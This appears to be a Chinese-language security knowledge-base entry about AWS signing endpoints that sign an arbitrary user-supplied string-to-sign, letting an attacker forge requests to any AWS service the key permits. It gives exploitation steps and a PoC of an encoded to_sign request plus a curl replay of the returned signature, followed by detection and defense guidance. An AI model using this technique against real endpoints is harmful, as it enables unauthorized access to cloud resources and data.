---
id: cloud-cloud-iam-arbitrary-to-sign-request-signing-any-aws-service
title: 签名接口直接对用户提交的待签字符串 to_sign（SigV4 string-to-sign）返回 AWS 签名：自造任意请求并套用该签名，可调用此 Access Key 有权限的任何 AWS 服务（不止 S3）
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: arbitrary-to-sign-request-signing-any-aws-service
tags:
- cloud
- aws
- sigv4
- signature
- to-sign
- s3
- cloud-iam
- arbitrary-signing
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1445
  verified_at: '2026-12-21T00:16:58+08:00'
  notes: 已对照原文最糟情况 to_sign 签名示例核对（示例值为原文占位）；dedup 无重复；无 affected_versions
url: /docs/cloud/cloud-iam/cloud-cloud-iam-arbitrary-to-sign-request-signing-any-aws-service/
draft: false
kb_aliases:
- to_sign 任意签名
- multipart_signature 签名接口
- 待签字符串可控 SigV4
- 自造 AWS 请求签名
- string-to-sign oracle
- 任意 AWS 服务签名
---

## 一句话结论

最糟的自定义签名逻辑是接口直接把用户提交的"待签字符串"（`to_sign`，即 SigV4 的 string-to-sign / 老版签名串）交给 AWS 密钥签名并返回签名值：攻击者就能自行构造任意 AWS 请求（任意服务、任意资源、任意方法）再套用这个签名，从而拿着该 Access Key 的全部权限去调用任何 AWS 服务，而不仅是 S3 上传。

## 原理

- **接口形态（原文"最糟的情况"）**：
  ```
  https://secure.example.com/api/file_upload_policies/multipart_signature?to_sign=GET%0A%0A%0A%0Ax-amz-date%3AFri%2C%2009%20Mar%202018%2000%3A11%3A28%20GMT%0A%2Fbucket-name%2F&datetime=Fri,%2009%20Mar%202018%2000:11:28%20GMT
  ```
  URL 解码 `to_sign` 得到
  ```
  GET\n\n\n\nx-amz-date:Fri, 09 Mar 2018 00:11:28 GMT\n/bucket-name/
  ```
  （HTTP 方法、空 Content-MD5、空 Content-Type、x-amz-date 头、资源路径 —— 正是签名算法的输入），服务端签名后返回 `0zfAa9zIBlXH76rTitXXXuhEyJI=`。
- **用法**：把返回的签名填进 Authorization 头即可重放该请求：
  ```
  curl -H "Authorization: AWS AKIAJAXXPZR2XXX7ZXXX:0zfAa9zIBlXH76rTitXXXuhEyJI=" \
       -H "x-amz-date: Fri, 09 Mar 2018 00:11:28 GMT" \
       https://s3.amazonaws.com/bucket-name/
  ```
  本例即 Bucket 根列表。
- **为什么危险**：签名算法对所有 AWS 服务通用（AWS Signature），接口对任何 to_sign 都签 → 攻击者可把待签串换成任意服务/资源/动作（不只 S3 路径），得到该 Access Key 被授权的每个 AWS 操作的合法签名。原文："相同的签名方法不仅仅用于 S3，这使您能够将您想要的每个请求，签署到 AWS-key 被允许使用的任何 AWService。"
- **误区**：以为接口只被用来签"上传 multipart"所需的那一小段，实际上它把用户的整个待签串当输入，等于把签名权交给攻击者。

## 触发条件

- 服务端存在签名接口，其 `to_sign`（待签串）或等价字段完全由请求参数提供，且未做白名单/结构校验（允许任意方法、任意资源路径、任意头）。
- 接口使用长期 Access Key（AK/SK）签名并同步返回签名值，未限制签名时长和资源 scope。
- 该 Access Key 具有超出预期的权限（哪怕只有其一，也可被用来调用）。

## 利用步骤

1. 找到签名接口（如 `.../multipart_signature?to_sign=...&datetime=...`），确认 `to_sign` 原样进入签名算法。
2. 按签名算法要求拼待签串（HTTP 方法、Content-MD5、Content-Type、x-amz-date、CanonicalizedResource 等），URL 编码后传给接口。
3. 取回签名值，放入 `Authorization: AWS <AccessKeyId>:<signature>` 头并带上对应 `x-amz-date` 头，请求目标 AWS 服务端点。
4. 先从 Bucket 根列表（`/bucket-name/`）等只读操作验证签名有效，再按该 key 的权限换成其它服务/资源请求（例如任意 S3 对象操作或其它 AWS API）。

## PoC

```text
# 1) 请求签名（原文示例；to_sign 为 URL 编码的待签串）
GET https://secure.example.com/api/file_upload_policies/multipart_signature
    ?to_sign=GET%0A%0A%0A%0Ax-amz-date%3AFri%2C%2009%20Mar%202018%2000%3A11%3A28%20GMT%0A%2Fbucket-name%2F
    &datetime=Fri,%2009%20Mar%202018%2000:11:28%20GMT
# -> 0zfAa9zIBlXH76rTitXXXuhEyJI=

# 2) 用返回签名重放请求
curl -H "Authorization: AWS AKIAJAXXPZR2XXX7ZXXX:0zfAa9zIBlXH76rTitXXXuhEyJI=" \
     -H "x-amz-date: Fri, 09 Mar 2018 00:11:28 GMT" \
     https://s3.amazonaws.com/bucket-name/
```

（示例值来自原文，未执行。）

## 变体与关联

- 关联（同篇文章其它签名逻辑漏洞）：[[cloud-cloud-iam-signed-url-key-traversal-bucket-root-listing]]、[[cloud-cloud-iam-signed-url-url-parser-confusion-bucket-root-listing]]、[[cloud-cloud-iam-temp-signed-redirect-s3-key-root-listing]]。
- 关联：`cloud-cloud-iam-frontend-sign-replay-uploadossdata-sts-bucket-takeover`（前端可复现签名 → 换取 STS）、`cloud-cloud-iam-mobile-credentials-api-operation-swap-s3-putobject-upload`（凭证签发接口 operation 可换 → 越权）。
- 变体：接口签的若是 SigV4（scope 含 region/service/日期），可篡改的字段更多（host、x-amz-content-sha256、query 参数）；老版 SigV2 只需方法+日期+资源；有些接口把签名返回后还能被用于任何 AWS 服务（原文结论）。
- 边界：接口若只签服务端拼好的固定结构、且把资源限定在某个前缀、使用 STS 短期凭证，则影响受限；若密钥权限极小，危害随权限缩小。

## 检测与防御

- 检测：签名接口参数中出现换行（`%0A`）、任意 HTTP 方法（PUT/DELETE）、非上传路径（`/`、`/bucket` 级、其他 AWS 端点）等异常待签串；签名后短时间内在其它 AWS 服务出现使用该签名的请求。
- 防御（原文）：永远不要基于用户请求参数创建 URL 签名；签名服务必须签服务端自己构造的、限定方法/资源/前缀/时长的待签串（不接受 to_sign 原文）；改用 STS 临时凭证 + 最小权限策略代替长期密钥签名；对签名接口限速、鉴权并审计。
